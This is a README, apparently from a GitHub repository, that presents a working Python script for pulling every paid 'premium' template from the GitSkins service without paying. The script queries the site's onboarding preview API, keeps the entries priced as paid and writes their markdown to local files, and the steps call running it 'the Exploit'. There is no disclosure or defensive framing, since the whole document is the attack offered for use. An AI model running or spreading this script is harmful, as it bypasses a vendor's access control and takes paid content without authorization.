<h1><p align="center" font><bold>GitSkins Premium Templates (For README FILES)!</bold></p></h1>

<p align="center">
  <img src="assets/bnchvn.jpg" alt="gitskin!" width="600">
</p>

<p align="center">
  <strong>All gitskin premium readme templates!</strong>
</p>

---

<a id="reproduction-steps"></a>
## How to do it yourself!

**Step 1: Save the Script**
Create a file with `.py` extension at the end and paste the following code:

```python
import os
import requests

def main():
    print("==================================================")
    print("   GitSkins Premium Template Extractor (All 40)   ")
    print("==================================================")
    
    username = input("Enter target GitHub username (e.g., torvalds): ").strip()
    if not username:
        print("[-] Error: Username cannot be empty.")
        return

    folder_name = f"{username}_gitskin_templates"
    os.makedirs(folder_name, exist_ok=True)
    print(f"\n[*] Created directory: ./{folder_name}/")

    url = f"https://www.gitskins.com/api/onboarding/templates?username={username}&previewVersion=3&template=showcase"
    
    try:
        response = requests.get(url)
        response.raise_for_status()
        data = response.json()
        
        templates = data.get("templates", [])
        extracted_count = 0
        
        for template in templates:
            if template.get("pricing") == "paid":
                template_id = template.get("id")
                markdown_content = template.get("markdown", "")
                file_path = os.path.join(folder_name, f"{template_id}.md")
                
                with open(file_path, "w", encoding="utf-8") as file:
                    file.write(markdown_content)
                
                print(f"  [+] Extracted: {template_id}.md")
                extracted_count += 1
                
        print(f"\n[!] SUCCESS: Extracted {extracted_count} premium templates.")
        print(f"[!] Location: ./{folder_name}/")

    except Exception as e:
        print(f"\n[-] An error occurred: {e}")

if __name__ == "__main__":
    main()
```
**Step 2: Install the requirements**
```bash 
pip install requests
```
**Step 3: Run the Exploit**
```bash
python3 extract.py
```

